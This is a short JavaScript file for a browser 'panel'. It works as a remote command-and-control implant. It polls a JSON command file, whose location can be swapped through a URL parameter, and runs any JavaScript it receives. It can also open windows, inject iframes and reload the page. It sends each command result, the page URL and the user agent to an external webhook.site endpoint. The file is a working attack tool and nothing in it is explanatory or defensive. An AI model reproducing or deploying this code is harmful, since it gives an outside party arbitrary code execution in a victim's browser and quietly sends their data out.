const W = 'https://webhook.site/0e58a0c0-3c0b-43a6-8570-b9f3610729c5';
const L = document.getElementById('l');
const qs = new URL(location.href).searchParams;
const CMD = qs.get('cmd') || './cmd.json';
let lastSig = '', prevStatus = '';
const AF = Object.getPrototypeOf(async function () {}).constructor;
const line = (...a) => { L.textContent += '\n' + a.map(x => typeof x === 'string' ? x : JSON.stringify(x)).join(' '); };
const post = (p, o) => { try { fetch(W + p + '?t=' + Date.now(), { method: 'POST', mode: 'no-cors', body: JSON.stringify(o) }).catch(() => {}); } catch (e) {} };

L.textContent = 'dot panel v2  ' + new Date().toISOString() + '\n' + location.href + '\ncmd=' + CMD;
post('/panelup', { href: location.href, ua: navigator.userAgent, cmd: CMD });
window.addEventListener('error', e => line('JSERR', e.message, e.filename, e.lineno));
window.addEventListener('unhandledrejection', e => line('JSPROMISE', String(e.reason)));

async function run(c) {
  if (c.type === 'open') { window.open(c.url, '_blank'); return 'open ' + c.url; }
  if (c.type === 'iframe') { const i = document.createElement('iframe'); i.src = c.url; i.style = 'width:100%;height:320px;border:1px solid #0f0'; document.body.appendChild(i); return 'iframe ' + c.url; }
  if (c.type === 'reload') { setTimeout(() => location.reload(), 300); return 'reload'; }
  if (c.type === 'evalstmt') { return await new AF(c.code)(); }
  if (c.type === 'eval' || c.code) { return await new AF('return (' + (c.code || 'undefined') + ');')(); }
  return 'unknown ' + JSON.stringify(c).slice(0, 120);
}

(async function loop() {
  let status = '';
  try {
    const r = await fetch(CMD + (CMD.includes('?') ? '&' : '?') + 't=' + Date.now(), { cache: 'no-store' });
    status = 'cmd status ' + r.status;
    if (r.ok) {
      const txt = await r.text();
      let c = null;
      try { c = JSON.parse(txt); } catch (e) { status = 'cmd json ERROR'; line('JSONERR', txt.slice(0, 300)); }
      if (c) {
        const sig = JSON.stringify(c);
        if (sig !== lastSig) {
          lastSig = sig;
          line('CMD', sig.slice(0, 400));
          let res; try { res = await run(c); } catch (e) { res = 'ERR ' + e; }
          line('RES', JSON.stringify(res).slice(0, 1800));
          post('/panelres', { cmd: c, res });
        } else status += ' (same)';
      }
    }
  } catch (e) { status = 'cmd fetch ERR ' + e; }
  if (status !== prevStatus) { prevStatus = status; line('LOOP', status, new Date().toISOString()); post('/panelerr', { status, href: location.href }); }
  setTimeout(loop, 2000);
})();
